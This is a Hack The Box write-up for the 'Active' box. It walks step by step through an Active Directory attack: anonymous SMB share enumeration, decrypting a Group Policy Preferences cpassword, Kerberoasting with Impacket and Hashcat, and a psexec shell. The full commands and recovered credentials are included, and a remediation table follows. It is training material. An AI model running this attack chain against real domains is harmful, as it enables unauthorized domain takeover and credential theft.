# HackTheBox — Active

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Windows (Active Directory Domain Controller)
**Target IP:** 10.10.10.100 *(HTB-assigned, changes per instance)*
**Domain:** `active.htb`
**Category:** OSCP-style Active Directory fundamentals — SMB enumeration, GPP credential recovery, Kerberoasting
**Flags redacted below — only method shown.**

## Summary

Active is a foundational Active Directory box that every OSCP-style AD student should be comfortable with cold. It demonstrates two of the most common real-world AD misconfigurations back to back: a legacy **Group Policy Preferences (GPP)** password left in a replicated SYSVOL share, and a **Kerberoastable** service account with a weak password tied to Domain Admin-equivalent rights. Neither issue requires any exploit code — both are abuses of legitimate AD features, which is exactly why they show up so often in real penetration tests and why this box is a staple study target.

## Enumeration

### Nmap

```bash
nmap -sC -sV -p- -oN nmap/active.txt 10.10.10.100
```

Key ports returned:

```
53/tcp    open  domain        Microsoft DNS
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: active.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  ncacn_http
636/tcp   open  tcpwrapped
3268/tcp  open  ldap
3269/tcp  open  tcpwrapped
5722/tcp  open  msrpc
9389/tcp  open  mc-nmf
49152+    open  msrpc (multiple high ports)
```

**Why this matters for enumeration strategy:** the combination of 88 (Kerberos), 389/3268 (LDAP, Global Catalog), and 445 (SMB), together with the LDAP service banner disclosing the domain name directly (`active.htb`), is the textbook signature of a Windows Domain Controller. This immediately tells you the methodology to follow: SMB/LDAP enumeration first (often unauthenticated access is possible), then look for credential material (GPP, SYSVOL scripts, descriptions fields), then pivot to Kerberos-based attacks (AS-REP roasting, Kerberoasting) once you have any valid account — even a low-privileged one.

### SMB Share Enumeration

```bash
smbmap -H 10.10.10.100
smbclient -L //10.10.10.100/ -N
```

```
Disk                    Permissions
----                    -----------
ADMIN$                  NO ACCESS
C$                      NO ACCESS
IPC$                    NO ACCESS
NETLOGON                NO ACCESS
Replication             READ ONLY
SYSVOL                  NO ACCESS
Users                   NO ACCESS
```

Only the **`Replication`** share was accessible anonymously. This share is the DFS-R (Distributed File System Replication) replica of SYSVOL, which every Domain Controller uses to distribute Group Policy Objects (GPOs) to domain members. It's frequently misconfigured to allow broader read access than SYSVOL itself, which is exactly the case here.

## Initial Access

### Harvesting the Replication Share

```bash
smbclient //10.10.10.100/Replication -N
smb: \> mget *
```

Recursively pulling the share's contents and searching for anything GPP-related:

```bash
find . -name "Groups.xml"
```

This located:

```
./active.htb/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Preferences/Groups/Groups.xml
```

### Understanding the GPP Vulnerability

`Groups.xml` is generated whenever an administrator uses Group Policy Preferences to push a local user/group configuration — historically including the ability to set a local account's password via GPO. Microsoft implemented this by encrypting the password with **AES-256 in CBC mode** and embedding the ciphertext in the `cpassword` attribute of the XML. The problem: in 2012, Microsoft **published the static AES private key** used for this feature in its MSDN documentation (as part of properly documenting the schema), because at the time it wasn't understood as a security-critical secret. The result is that **any** `cpassword` value found in **any** GPP XML file, from any domain, anywhere, can be decrypted instantly by anyone, since the "secret" key is identical and public for every Windows GPP deployment that ever existed. Microsoft patched the actual GPP *feature* in MS14-025 (preventing new passwords from being set this way) but could not retroactively fix deployments where the file had already been created and distributed.

```xml
<Properties action="U" newName="" fullName="" description="" cpassword="edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ" changeDisabled="0" noChange="0" neverExpires="0" acctDisabled="0" userName="active.htb\SVC_TGS"/>
```

### Decrypting the Credential

```bash
gpp-decrypt "edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ"
```

```
GPPstillStandingStrong2k18
```

Recovered credential:

```
active.htb\SVC_TGS : GPPstillStandingStrong2k18
```

### Validating Access

```bash
smbmap -H 10.10.10.100 -d active.htb -u SVC_TGS -p GPPstillStandingStrong2k18
```

This credential unlocked read access to three additional shares: `NETLOGON`, `SYSVOL`, and critically, **`Users`** — exposing every domain user's home directory, including `SVC_TGS`'s own desktop:

```bash
smbclient //10.10.10.100/Users -U active.htb\\SVC_TGS%GPPstillStandingStrong2k18
smb: \> cd SVC_TGS\Desktop
smb: \> get user.txt
```

`user.txt` was retrieved, confirming an authenticated foothold (note: this box doesn't actually require an interactive shell to obtain the user flag — SMB read access alone suffices, which is a useful reminder that "access" doesn't always mean "shell").

## Privilege Escalation

### Why Kerberoasting Is the Next Logical Step

With a valid domain credential in hand and port 88 (Kerberos) open, **Kerberoasting** is the natural next move on any AD box. The attack works because of how Kerberos service tickets (TGS) are constructed: any authenticated domain user can request a TGS for **any** service that has a registered Service Principal Name (SPN) — this is normal Kerberos behavior, required so clients can authenticate to services without the KDC needing to broker every single request live. The TGS returned is encrypted using a key derived from the **service account's own password hash** (specifically, RC4-HMAC or AES depending on configuration). Since the requesting client never needs to prove it knows that password to *receive* the ticket, an attacker can request tickets for every SPN-bearing account in the domain and then crack them **completely offline**, with no further interaction with the DC and no account lockout risk.

```bash
impacket-GetUserSPNs -request -dc-ip 10.10.10.100 active.htb/SVC_TGS -save -outputfile kerb.out
```

(Password prompt: `GPPstillStandingStrong2k18`)

This returned a TGS for an SPN tied to the **Administrator** account itself — meaning the service in question (often a legacy or demo service) is running under the highest-privileged account in the domain, a very common and very dangerous real-world misconfiguration (service accounts should never be tied to the actual Administrator account).

### Cracking the Ticket Offline

```bash
hashcat -m 13100 -a 0 kerb.out /usr/share/wordlists/rockyou.txt --force
```

```
Administrator : Ticketmaster1968
```

Mode `13100` corresponds to Kerberos 5 TGS-REP etype 23 (RC4), the standard Kerberoasting hash format.

### Validating and Exploiting Domain Admin Access

```bash
smbmap -H 10.10.10.100 -d active.htb -u administrator -p Ticketmaster1968
```

This confirmed full read/write access across every share, including `C$` — meaning this account has local Administrator rights on the DC (expected, since it's the actual built-in Administrator account).

Two equally valid routes to a shell from here:

```bash
# Direct file access
smbclient //10.10.10.100/C$ -U active.htb\\administrator%Ticketmaster1968

# Remote command execution
impacket-psexec active.htb/administrator:Ticketmaster1968@10.10.10.100
```

`psexec.py` works by uploading a service binary to `ADMIN$`, registering it as a Windows service via SCM (Service Control Manager) over SMB/RPC, and starting it — which spawns a `SYSTEM`-level process that pipes back an interactive shell. This is functionally identical to the legitimate Sysinternals PsExec tool and is detected by most EDR products, which is worth knowing for OSCP exam methodology: in a real engagement or exam environment with monitoring, prefer `wmiexec.py` (uses WMI, leaves a lighter footprint) or `smbexec.py` as alternatives if `psexec.py` is flagged.

`root.txt` was retrieved from the Administrator's desktop, confirming full domain compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Readable `Replication` share (anonymous) | SMB null session allowed browsing SYSVOL's DFS-R replica without authentication | Disable anonymous/null session access to SMB shares (`RestrictAnonymous=1` or `2`); apply least-privilege ACLs even to default AD-created shares |
| GPP password decryption | A Group Policy Preference password was set using a feature whose encryption key Microsoft has published publicly since 2012 | Never use GPP to set or store passwords — the feature has been deprecated since MS14-025 (2014); search existing GPOs for any remaining `cpassword` attributes and remove/rotate them immediately if found (this is a very common finding in real-world audits even years after the public disclosure) |
| Kerberoastable account tied to Administrator | A service account with a registered SPN shared its Kerberos ticket-encryption material with the actual, highest-privileged domain account, and used a dictionary-crackable password | Never configure a service to run as/with the built-in Administrator account; use dedicated service accounts with least privilege; enforce long (25+ character), random passwords on all service accounts, or use Group Managed Service Accounts (gMSA), which rotate credentials automatically and are not practically crackable |

## Tools Used

- `nmap` — port/service scanning
- `smbmap` / `smbclient` — SMB enumeration and file access
- `gpp-decrypt` — GPP `cpassword` decryption
- Impacket (`GetUserSPNs.py`, `psexec.py`) — Kerberoasting and remote code execution
- Hashcat (mode 13100) — offline Kerberos ticket cracking

## OSCP-Style Notes

- This box tests the full "low-priv credential → domain admin" chain in miniature. On the exam, always check unauthenticated SMB access *first*, before trying any brute force or exploit — it's the lowest-effort, highest-yield step.
- `Groups.xml` (and its less common cousins `Services.xml`, `ScheduledTasks.xml`, `Printers.xml`, `Drives.xml`) should always be searched for by name across any writable or readable share you find on an AD box — GPP credential leaks remain one of the single most common initial-access vectors in both labs and real assessments.
- Kerberoasting requires **zero special tooling beyond Impacket and Hashcat** and works against any domain account with valid creds — it costs nothing to try it immediately after getting any foothold, even a low-privileged one.
